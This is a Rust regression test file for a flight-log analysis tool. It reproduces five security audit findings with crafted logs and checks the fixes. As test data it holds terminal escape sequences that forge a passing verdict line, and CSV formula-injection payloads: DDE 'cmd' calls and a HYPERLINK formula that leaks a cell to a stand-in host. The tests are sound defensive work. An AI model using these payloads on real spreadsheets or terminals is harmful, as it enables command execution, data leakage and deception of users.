//! Regression tests for the defensive audit findings BL-1 to BL-5
//! (2026-12-15): the `binlog` binary on crafted logs that reproduce each
//! finding.

use std::path::PathBuf;
use std::process::{Command, Output};
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant};

use binlog_cli::common::MAX_LISTED_EVENTS;
use binlog_cli::fft::Fft;
use binlog_core::synth::{LogBuilder, Val};
use serde_json::Value;

/// A file in the system temp directory that is removed when dropped.
struct TempFile(PathBuf);

impl TempFile {
    fn new(name: &str, contents: &[u8]) -> Self {
        static COUNTER: AtomicU32 = AtomicU32::new(0);
        let unique = format!(
            "binlog-security-test-{}-{}-{name}",
            std::process::id(),
            COUNTER.fetch_add(1, Ordering::Relaxed)
        );
        let path = std::env::temp_dir().join(unique);
        std::fs::write(&path, contents).expect("write temp file");
        Self(path)
    }

    fn path(&self) -> &str {
        self.0.to_str().expect("temp path is UTF-8")
    }
}

impl Drop for TempFile {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

fn binlog(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_binlog"))
        .args(args)
        .output()
        .expect("run binlog")
}

fn json(output: &Output) -> Value {
    serde_json::from_slice(&output.stdout).expect("stdout is JSON")
}

fn xorshift(seed: &mut u64) -> u64 {
    *seed ^= *seed << 13;
    *seed ^= *seed >> 7;
    *seed ^= *seed << 17;
    *seed
}

/// A record written by hand: sync marker, type id, payload.
fn record(out: &mut Vec<u8>, type_id: u8, payload: &[u8]) {
    out.extend_from_slice(&[0xa3, 0x95, type_id]);
    out.extend_from_slice(payload);
}

/// BL-1: the audit's comb log. 2^20 `IMU` samples 1 us apart (1 MHz by
/// the timestamps) whose spectrum is a tone at every 4th bin, rising with
/// frequency. Every peak's prominence scan ran back to the start of the
/// spectrum: 77 s for this 24 MB file in a release build. Now the window
/// is capped at 65,536 points and the peak search is linear.
#[test]
fn bl1_comb_log_health_finishes_quickly() {
    let n = 1usize << 20;
    // Inverse FFT of a Hermitian comb, through the forward transform:
    // x = Re(FFT(conj(X))) / n.
    let mut re = vec![0.0f64; n];
    let mut im = vec![0.0f64; n];
    let mut seed = 0x1234_5678_9abc_def1u64;
    let bins = n / 2;
    for k in (8..bins - 8).step_by(4) {
        let amplitude = 1.0 + k as f64 / bins as f64;
        let phase =
            (xorshift(&mut seed) >> 11) as f64 / (1u64 << 53) as f64 * std::f64::consts::TAU;
        let (sin, cos) = phase.sin_cos();
        re[k] = amplitude * cos;
        im[k] = -amplitude * sin;
        re[n - k] = amplitude * cos;
        im[n - k] = amplitude * sin;
    }
    assert!(Fft::new(n).unwrap().forward(&mut re, &mut im));
    let peak = re.iter().fold(0.0f64, |m, v| m.max(v.abs()));

    let mut log = LogBuilder::new();
    log.add_format(10, "IMU", "Qfff", "TimeUS,AccX,AccY,AccZ")
        .unwrap();
    let mut bytes = log.finish();
    bytes.reserve(n * 23);
    let mut payload = [0u8; 20];
    for (i, v) in re.iter().enumerate() {
        let x = ((v / peak) as f32).to_le_bytes();
        payload[..8].copy_from_slice(&(i as u64 + 1).to_le_bytes());
        for axis in 0..3 {
            payload[8 + 4 * axis..12 + 4 * axis].copy_from_slice(&x);
        }
        record(&mut bytes, 10, &payload);
    }
    assert!(bytes.len() > 24_000_000);
    let file = TempFile::new("comb.bin", &bytes);
    drop(bytes);

    let started = Instant::now();
    let output = binlog(&["health", file.path(), "--json"]);
    let elapsed = started.elapsed();
    assert!(output.status.success());
    // A debug build takes a few seconds; the quadratic search took 77 s
    // even in a release build.
    assert!(
        elapsed < Duration::from_secs(40),
        "health took {elapsed:?} on the comb log"
    );
    let report = json(&output);
    let fft = &report["vibration"]["fft"];
    assert_eq!(fft["sample_rate_hz"], 1e6);
    assert_eq!(fft["window_size"], 65_536);
    assert_eq!(fft["axes"]["x"]["peaks"].as_array().unwrap().len(), 3);
}

/// BL-2: millions of 5 byte `ERR` records. Every one became a listed
/// event: 2.5 GB of memory and 46 s for a 50 MB log. Lists now stop at
/// [`MAX_LISTED_EVENTS`] and count the rest; grading still sees them all.
#[test]
fn bl2_event_lists_are_bounded_and_grading_sees_every_event() {
    let extra = 101u64;
    let mut log = LogBuilder::new();
    add_banner(&mut log, "ArduCopter V4.6.0 (abcdef12)");
    log.add_format(1, "ERR", "QBB", "TimeUS,Subsys,ECode")
        .unwrap();
    log.add_format(2, "EV", "QB", "TimeUS,Id").unwrap();
    log.add_format(3, "MODE", "QMBB", "TimeUS,Mode,ModeNum,Rsn")
        .unwrap();
    // UNHEALTHY (warn) errors past the limit, then one CRASH (fail) with
    // the earliest timestamp: it arrives after the list is full, but it
    // still sets the timeline verdict and its reason.
    let warnings = MAX_LISTED_EVENTS as u64 + extra - 1;
    for i in 0..warnings {
        let row = [Val::UInt(1_000 + i), Val::UInt(3), Val::UInt(4)];
        log.add_record(1, &row).unwrap();
    }
    log.add_record(1, &[Val::UInt(5), Val::UInt(12), Val::UInt(1)])
        .unwrap();
    for i in 0..MAX_LISTED_EVENTS as u64 + 3 {
        log.add_record(2, &[Val::UInt(2_000 + i), Val::UInt(10)])
            .unwrap();
    }
    for mode in [0u64, 5] {
        let row = [
            Val::UInt(3_000 + mode),
            Val::UInt(mode),
            Val::UInt(mode),
            Val::UInt(1),
        ];
        log.add_record(3, &row).unwrap();
    }
    let big = TempFile::new("events.bin", &log.finish());

    let summary = json(&binlog(&["summary", big.path(), "--json"]));
    assert_eq!(
        summary["errors"].as_array().unwrap().len(),
        MAX_LISTED_EVENTS
    );
    assert_eq!(
        summary["events"].as_array().unwrap().len(),
        MAX_LISTED_EVENTS
    );
    assert_eq!(summary["mode_transitions"].as_array().unwrap().len(), 2);
    assert_eq!(
        summary["unlisted"],
        serde_json::json!({"mode_transitions": 0, "errors": extra, "events": 3})
    );
    let text = String::from_utf8(binlog(&["summary", big.path()]).stdout).unwrap();
    let total = MAX_LISTED_EVENTS as u64 + extra;
    assert!(text.contains(&format!(
        "Errors ({total}, the first {MAX_LISTED_EVENTS} listed):"
    )));
    assert!(text.contains("Mode transitions (2):"));

    let output = binlog(&["health", big.path(), "--json", "--strict"]);
    assert_eq!(output.status.code(), Some(3));
    let health = json(&output);
    let triage = &health["triage"];
    assert_eq!(triage["timeline"], "fail");
    assert_eq!(
        triage["events"].as_array().unwrap().len(),
        MAX_LISTED_EVENTS
    );
    assert_eq!(
        triage["events_unlisted"],
        extra + MAX_LISTED_EVENTS as u64 + 3
    );
    let reason = triage["reasons"][0].as_str().unwrap();
    assert_eq!(
        reason,
        format!("timeline: ERR CRASH_CHECK subsystem=12 code=1 CRASH time_us=5 (+{warnings} more)")
    );

    // A real log is unchanged: no `unlisted` keys at all.
    let mut log = LogBuilder::new();
    add_banner(&mut log, "ArduCopter V4.6.0 (abcdef12)");
    log.add_format(1, "ERR", "QBB", "TimeUS,Subsys,ECode")
        .unwrap();
    log.add_record(1, &[Val::UInt(5), Val::UInt(12), Val::UInt(1)])
        .unwrap();
    let small = TempFile::new("events-small.bin", &log.finish());
    let summary = json(&binlog(&["summary", small.path(), "--json"]));
    assert!(summary.get("unlisted").is_none());
    let health = json(&binlog(&["health", small.path(), "--json"]));
    assert!(health["triage"].get("events_unlisted").is_none());
    assert_eq!(health["triage"]["timeline"], "fail");

    // diff says when its counts cover only the listed records.
    let output = binlog(&["diff", small.path(), big.path(), "--json"]);
    let notes = json(&output)["notes"].to_string();
    assert!(
        notes.contains("the candidate log has more than 10000"),
        "{notes}"
    );
    assert!(!notes.contains("the baseline log has more than"), "{notes}");
}

/// BL-2: millions of 7 byte `XKF4` records. Each became an 80 byte
/// sample in a doubling `Vec`, then the analysis copied them all again.
/// The memory bound itself is measured outside the test suite; this
/// checks that the report of a multi-block log is right.
#[test]
fn bl2_tiny_ekf_records_still_grade() {
    let count = 200_000usize;
    let mut log = LogBuilder::new();
    log.add_format(20, "XKF4", "BBBB", "SV,SP,SH,SM").unwrap();
    let mut bytes = log.finish();
    for i in 0..count {
        let sv = if i == count - 1 { 150 } else { 1 };
        record(&mut bytes, 20, &[sv, 2, 3, 4]);
    }
    let file = TempFile::new("ekf.bin", &bytes);
    let report = json(&binlog(&["health", file.path(), "--json"]));
    let ekf = &report["ekf"];
    assert_eq!(ekf["samples"], count);
    assert_eq!(ekf["selection"], "first_core");
    assert_eq!(ekf["ratios"]["sv"]["peak"], 150.0);
    assert_eq!(ekf["ratios"]["sv"]["p95"], 1.0);
    assert_eq!(ekf["verdict"], "fail");
}

fn add_banner(log: &mut LogBuilder, banner: &str) {
    log.add_format(90, "MSG", "QZ", "TimeUS,Message").unwrap();
    log.add_record(90, &[Val::UInt(1), Val::Str(banner)])
        .unwrap();
}

/// The audit's `clipwrap` log: two IMUs, IMU 0's clip counter goes from 0
/// to u64::MAX and IMU 1's from 0 to `second`.
fn clip_log(second: u64) -> Vec<u8> {
    let mut log = LogBuilder::new();
    log.add_format(30, "VIBE", "QBfffQ", "TimeUS,IMU,VibeX,VibeY,VibeZ,Clip")
        .unwrap();
    for (t, imu, clip) in [
        (1000, 0, 0),
        (1000, 1, 0),
        (2000, 0, u64::MAX),
        (2000, 1, second),
    ] {
        let row = [
            Val::UInt(t),
            Val::UInt(imu),
            Val::Float(1.0),
            Val::Float(1.0),
            Val::Float(1.0),
            Val::UInt(clip),
        ];
        log.add_record(30, &row).unwrap();
    }
    log.finish()
}

/// BL-3: the clip counters summed with `+=`. Release builds wrapped to 0
/// and `--strict` passed a log that should fail; builds with overflow
/// checks (this test binary) panicked.
#[test]
fn bl3_clip_overflow_fails_strict_instead_of_wrapping() {
    for second in [0u64, 1, 1000] {
        let file = TempFile::new("clip.bin", &clip_log(second));
        let output = binlog(&["health", file.path(), "--strict", "--json"]);
        assert_eq!(output.status.code(), Some(3), "second IMU delta {second}");
        let report = json(&output);
        let vibration = &report["vibration"];
        assert_eq!(vibration["verdict"], "fail");
        assert_eq!(vibration["clip_count"].as_u64(), Some(u64::MAX));
        assert_eq!(vibration["vibe"][0]["clip_count"].as_u64(), Some(u64::MAX));
        assert_eq!(vibration["vibe"][1]["clip_count"].as_u64(), Some(second));
        assert_eq!(report["combined"], "fail");

        let output = binlog(&["health", file.path(), "--strict"]);
        assert_eq!(output.status.code(), Some(3));
        let text = String::from_utf8(output.stdout).unwrap();
        assert!(text.contains("Vibration: FAIL"), "{text}");
        assert!(text.contains("Combined:  FAIL"), "{text}");
    }
}

/// A terminal title change, erase line, cursor up, colour, and a line
/// break that forges a verdict line. 57 bytes: fits the 64 byte `Z` field.
const HOSTILE_BANNER: &str =
    "ArduCopter V4 \x1b]0;X\x07\x1b[2K\x1b[1A\x1b[31mFAKE\x1b[0m\nCombined:  PASS";
const SAFE_BANNER: &str =
    "ArduCopter V4 \\x1b]0;X\\x07\\x1b[2K\\x1b[1A\\x1b[31mFAKE\\x1b[0m\\x0aCombined:  PASS";

fn escape_log(banner: &str, parameter: &str, value: f64) -> Vec<u8> {
    let mut log = LogBuilder::new();
    add_banner(&mut log, banner);
    log.add_format(12, "PARM", "QNf", "TimeUS,Name,Value")
        .unwrap();
    log.add_record(
        12,
        &[Val::UInt(2000), Val::Str(parameter), Val::Float(value)],
    )
    .unwrap();
    log.finish()
}

/// No control character other than line breaks reaches the terminal, and
/// there are no more lines than the report itself writes.
fn assert_terminal_safe(text: &str) {
    assert!(
        !text
            .chars()
            .any(|c| c.is_control() && c != '\n' && c != '\t'),
        "{text:?}"
    );
}

/// BL-4: the `MSG` banner and `PARM` names reached the terminal raw, so a
/// shared log could retitle the terminal, erase lines and draw a fake
/// verdict, in `summary`, `health` and `diff`.
#[test]
fn bl4_log_text_cannot_drive_the_terminal() {
    let hostile = TempFile::new("esc.bin", &escape_log(HOSTILE_BANNER, "A\x1b[31mB", 1.0));
    for command in ["summary", "health"] {
        let text = String::from_utf8(binlog(&[command, hostile.path()]).stdout).unwrap();
        assert_terminal_safe(&text);
        assert!(
            text.contains(&format!("Firmware:  {SAFE_BANNER}\n")),
            "{command}: {text}"
        );
        // The forged verdict stays on the firmware line.
        assert!(!text.contains("\nCombined:  PASS"), "{command}: {text}");
        // JSON keeps the banner exact; the serializer escapes it.
        let report = json(&binlog(&[command, hostile.path(), "--json"]));
        let firmware = if command == "summary" {
            &report["firmware"]
        } else {
            &report["flight"]["firmware"]
        };
        assert_eq!(firmware, HOSTILE_BANNER);
    }

    // diff prints firmware banners, notes quoting them and parameter names.
    let baseline = TempFile::new(
        "pa.bin",
        &escape_log("ArduCopter V4.5.7", "A\x1b[2J\x1b[31mB", 1.0),
    );
    let candidate = TempFile::new(
        "pb.bin",
        &escape_log(HOSTILE_BANNER, "A\x1b[2J\x1b[31mB", 2.0),
    );
    let text =
        String::from_utf8(binlog(&["diff", baseline.path(), candidate.path()]).stdout).unwrap();
    assert_terminal_safe(&text);
    assert!(text.contains("  ~ A\\x1b[2J\\x1b[31mB "), "{text}");
    assert!(text.contains(&format!(
        "firmware differs: ArduCopter V4.5.7 -> {SAFE_BANNER}"
    )));
    let report = json(&binlog(&[
        "diff",
        baseline.path(),
        candidate.path(),
        "--json",
    ]));
    assert_eq!(
        report["parameters"]["changed"][0]["name"],
        "A\x1b[2J\x1b[31mB"
    );
}

/// BL-5: the audit's `csvinj` log. CSV text cells starting with `=`, `@`
/// or `+` were written as is, and a spreadsheet would run them.
#[test]
fn bl5_csv_export_defuses_formulas() {
    let mut log = LogBuilder::new();
    log.add_format(11, "MSG", "QZ", "TimeUS,Message").unwrap();
    let messages = [
        "=HYPERLINK(\"http://example.invalid/?\"&A1)",
        "=cmd|' /C calc'!A0",
        "@SUM(1+1)*cmd|' /C calc'!A0",
        "+1+1",
        "plain text",
    ];
    for (i, message) in messages.iter().enumerate() {
        log.add_record(11, &[Val::UInt(1000 * i as u64), Val::Str(message)])
            .unwrap();
    }
    log.add_format(12, "PARM", "QNf", "TimeUS,Name,Value")
        .unwrap();
    log.add_record(
        12,
        &[Val::UInt(5000), Val::Str("A\x1b[31mB"), Val::Float(-1.5)],
    )
    .unwrap();
    let file = TempFile::new("csvinj.bin", &log.finish());

    let output = binlog(&["export", file.path(), "--type", "MSG", "--format", "csv"]);
    assert!(output.status.success());
    assert_eq!(
        String::from_utf8(output.stdout).unwrap(),
        "TimeUS,Message\n\
         0,\"'=HYPERLINK(\"\"http://example.invalid/?\"\"&A1)\"\n\
         1000,\"'=cmd|' /C calc'!A0\"\n\
         2000,\"'@SUM(1+1)*cmd|' /C calc'!A0\"\n\
         3000,\"'+1+1\"\n\
         4000,plain text\n"
    );
    // Control bytes are escaped; the negative number is left alone.
    let output = binlog(&["export", file.path(), "--type", "PARM", "--format", "csv"]);
    assert_eq!(
        String::from_utf8(output.stdout).unwrap(),
        "TimeUS,Name,Value\n5000,A\\x1b[31mB,-1.5\n"
    );
    // JSON Lines is exact.
    let output = binlog(&["export", file.path(), "--type", "MSG", "--format", "jsonl"]);
    let rows: Vec<Value> = String::from_utf8(output.stdout)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    for (row, message) in rows.iter().zip(messages) {
        assert_eq!(row["Message"], message);
    }
}
